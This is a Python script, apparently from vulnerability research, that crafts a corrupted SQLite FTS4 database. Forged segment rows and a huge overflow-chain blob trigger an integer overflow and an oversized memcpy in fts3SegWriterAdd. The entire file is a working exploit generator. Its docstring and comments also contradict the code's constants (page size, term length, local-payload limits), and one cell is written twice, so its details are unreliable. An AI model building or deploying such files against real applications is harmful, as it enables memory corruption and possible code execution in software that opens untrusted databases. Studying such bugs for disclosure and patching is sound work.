#!/usr/bin/env python3
"""build_fts3_823.py - build the lab DB for SQLite upstream check-in 8a7ca3d
(anthropic-20261216 bug 23; FTS3/4 fts3SegWriterAdd nReq int overflow).

Recipe (see RAPPORT.md part B):
  * FTS4 table t (page_size 16384) with 16 level-0 segments in t_segdir:
      15 filler root-only segments (term '0'),
      1 forged segment at idx 15: start_block=1, leaves_end_block=2, end_block=2,
        root=NULL  -> reads t_segments blockid 1 (block A) then blockid 2 (block B);
      plus 1 level-1 segment so that bIgnoreEmpty=0 during the level-0 merge.
  * block A (real blob, 4006 bytes): leaf with one term T1='a'*4000 (doclist 2 bytes).
  * block B: a 2 147 483 641-byte blob (declared length 0x7FFFFFF9 via the record's
    serial type 0xFFFFFFFE; stored in a ~2.15 GB overflow chain so that
    sqlite3_blob_read() succeeds). First bytes: nPrefix=4000, nSuffix=1, 'b',
    nDoclist=0x7FFFFFF0.  -> T2 = T1+'b', nDoclist huge.
  * INSERT INTO t(a) VALUES('0') -> pending flush -> fts3AllocateSegdirIdx(level 0)
    sees idx 16 -> fts3SegmentMerge(level 0) -> reader reads block 2 ->
    fts3SegWriterAdd(T2): nData>0 && nData+nReq>nNodeSize -> flush leaf, nTerm
    reset, nReq = 1 + varlen(4001) + 4001 + 5 + 0x7FFFFFF0 = 0x80000FA1 (int32
    overflow -> negative) -> no realloc -> memcpy(aData, aDoclist, 0x7FFFFFF0).
Static/lab only (no device).
"""
import os, shutil, struct, subprocess, sys

PAGE = 4096
USABLE = 4096
MINLOCAL = ((USABLE - 12) * 32 // 255) - 23      # 2031
MAXLOCAL = USABLE - 35                            # 16349
L1 = 300                                           # length of T1
LBL0B = 0x7FFFFEEB                                 # declared block-B blob length (nByte+20 <= SQLITE_MAX_ALLOCATION_SIZE)
LEN_B = L1 + 1                                     # T2 length (4001)
DOCLIST_B = LBL0B - 9                              # nDoclist claimed by block B
PAYLOAD_B = 7 + LBL0B                              # record payload (hdr 7 + blob)

def varint(v):
    """SQLite varint encoder (1..9 bytes)."""
    if v < 0:
        raise ValueError(v)
    if v <= 0x7f:
        return bytes([v])
    out = []
    if v > 0x00FFFFFFFFFFFFFF:
        last = v & 0xff
        v >>= 8
        for _ in range(8):
            out.append((v & 0x7f) | 0x80)
            v >>= 7
        out.reverse()
        return bytes(out + [last])
    while v:
        out.append(v & 0x7f)
        v >>= 7
    out.reverse()
    return bytes([b | 0x80 for b in out[:-1]] + [out[-1]])

def fts3varint(v):
    """FTS3 node varint: 7 bits per byte, low group first (sqlite3Fts3PutVarint)."""
    out = bytearray()
    while True:
        out.append((v & 0x7f) | 0x80)
        v >>= 7
        if v == 0:
            break
    out[-1] &= 0x7f
    return bytes(out)

def rec_int_pk_null_blob(blen):
    """record for a rowid table whose col0 is INTEGER PRIMARY KEY (stored NULL)
    and col1 is a blob of length blen.  Returns (header, header_len)."""
    st1 = 12 + 2 * blen
    hdr = varint(4 + 0 + len(varint(st1)))  # placeholder replaced below
    body_hdr = bytes([0x00]) + varint(st1)
    hlen = len(varint(0)) + len(body_hdr)
    # hdr size varint length depends on hlen; iterate once
    h = varint(hlen) + body_hdr
    assert len(h) == hlen, (len(h), hlen)
    return h

def sql(db, script):
    r = subprocess.run([SQLITE_PG, db], input=script.encode(), capture_output=True)
    if r.returncode != 0:
        raise SystemExit("sql failed: %s\n%s" % (r.returncode, r.stderr.decode()[:2000]))
    return r.stdout.decode()

SQLITE_PG = os.environ.get("SQLITE353_PG", "/tmp/fts5-154742/bin/sqlite3_353_pg")

def main():
    base = sys.argv[1]
    out = sys.argv[2]
    shutil.copyfile(base, out)
    info = sql(out, "SELECT name||' '||rootpage FROM sqlite_schema WHERE name IN ('t_segments','t_segdir');")
    roots = dict(l.split() for l in info.strip().splitlines())
    seg_page = int(roots["t_segments"])
    segdir_page = int(roots["t_segdir"])
    row = sql(out, "SELECT hex(root) FROM t_segdir WHERE level=0 LIMIT 1;").strip()
    filler_root = row
    # 1. segdir: 15 fillers (level 0 idx 0..14) + forged (idx 15) + level-1 row.
    stmts = [".dbconfig defensive off", "DELETE FROM t_segdir;"]
    for i in range(15):
        stmts.append("INSERT INTO t_segdir VALUES(0,%d,0,0,0,x'%s');" % (i, filler_root))
    stmts.append("INSERT INTO t_segdir VALUES(0,15,1,2,2,NULL);")
    stmts.append("INSERT INTO t_segdir VALUES(1,0,0,0,0,x'%s');" % filler_root)
    stmts.append("DELETE FROM t_segments;")
    stmts.append("INSERT INTO t_segments VALUES(1,zeroblob(8));")
    stmts.append("INSERT INTO t_segments VALUES(2,zeroblob(8));")
    sql(out, "\n".join(stmts) + "\n")
    data = bytearray(open(out, "rb").read())
    assert len(data) >= (seg_page) * PAGE, "page missing"
    # page count from header
    npage = struct.unpack(">I", data[28:32])[0]
    assert npage * PAGE <= len(data), (npage, len(data))
    # 2. block A (4006 bytes): leaf node, one term T1='a'*L1, doclist 2 bytes
    docA = bytes([0x01, 0x00])
    blockA = fts3varint(0) + fts3varint(L1) + b"a" * L1 + fts3varint(len(docA)) + docA
    assert len(blockA) == L1 + 6, len(blockA)
    # 3. block B first bytes (local payload): entry for T2
    blockB_head = fts3varint(L1) + fts3varint(1) + b"b" + fts3varint(DOCLIST_B)
    assert len(blockB_head) == 9, len(blockB_head)
    # record payloads
    hdrA = rec_int_pk_null_blob(len(blockA))
    payA = hdrA + blockA
    assert len(payA) <= MAXLOCAL
    cellA = varint(len(payA)) + varint(1) + payA
    hdrB = rec_int_pk_null_blob(LBL0B)
    assert len(hdrB) == 7, len(hdrB)
    nl = MINLOCAL + (PAYLOAD_B - MINLOCAL) % (USABLE - 4)
    if nl > MAXLOCAL:
        nl = MINLOCAL
    assert nl >= 9 + len(hdrB)
    localB = (hdrB + blockB_head + bytes(nl))[:nl]
    assert len(localB) == nl
    first_ovfl_page = npage + 1
    cellB = varint(PAYLOAD_B) + varint(2) + localB + struct.pack(">I", first_ovfl_page)
    # 4. write page seg_page as a table leaf with 2 cells (rowid 1, 2)
    page = bytearray(PAGE)
    page[0] = 0x0D
    content = PAGE
    content -= len(cellB); cellB_off = content
    content -= len(cellA); cellA_off = content
    assert content >= 12, content
    page[content:content + len(cellA)] = cellA
    page[cellA_off:cellA_off + len(cellA)] = cellA
    page[cellB_off:cellB_off + len(cellB)] = cellB
    struct.pack_into(">H", page, 1, 0)          # first freeblock = 0
    struct.pack_into(">H", page, 3, 2)          # nCell
    struct.pack_into(">H", page, 5, content)    # cell content offset
    page[7] = 0                                  # fragmented free bytes
    struct.pack_into(">H", page, 8, cellA_off)   # ptr[0] -> rowid 1
    struct.pack_into(">H", page, 10, cellB_off)  # ptr[1] -> rowid 2
    data[(seg_page - 1) * PAGE: seg_page * PAGE] = page
    # 5. overflow chain for block B: PAYLOAD_B - nl bytes, 16380 per page
    ovfl_cap = USABLE - 4
    rem = PAYLOAD_B - nl
    nov = (rem + ovfl_cap - 1) // ovfl_cap
    # page numbers of the overflow chain; the pending-byte page (offset 0x40000000)
    # can never be used by SQLite (PAGER_SJ_PGNO) -> skip it.
    pending_page = (0x40000000 // PAGE) + 1
    pages = []
    pg = npage + 1
    while len(pages) < nov:
        if pg == pending_page:
            pg += 1
        pages.append(pg)
        pg += 1
    total_pages = pages[-1]
    # page 1 header: change counter, page count, version-valid-for
    cc = struct.unpack(">I", data[24:28])[0] + 1
    struct.pack_into(">I", data, 24, cc)
    struct.pack_into(">I", data, 28, total_pages)
    struct.pack_into(">I", data, 92, cc)
    with open(out, "r+b") as f:
        # write back pages 1..npage (page 3 + page 1 header)
        f.seek(0)
        f.write(data[:npage * PAGE])
        # write overflow pages: [4-byte next][payload bytes, zeros]
        zero = bytes(ovfl_cap)
        # write each overflow page at its (possibly non-contiguous) page number
        for i in range(nov):
            pgno = pages[i]
            nxt = pages[i + 1] if i + 1 < nov else 0
            f.seek((pgno - 1) * PAGE)
            f.write(struct.pack(">I", nxt))
            f.write(zero)
        f.seek(total_pages * PAGE)
        # the first overflow bytes continue block B after the local payload:
        # localB already holds the whole 9-byte block-B header + zeros -> nothing
        # to patch (block B bytes after the 9-byte header are zeros).
        f.truncate()
    print("base=%s out=%s seg_page=%d segdir_page=%d page_count=%d nov=%d nLocal=%d LEN=%.2f GiB"
          % (base, out, seg_page, segdir_page, total_pages, nov, nl, total_pages * PAGE / 2**30))

if __name__ == "__main__":
    main()
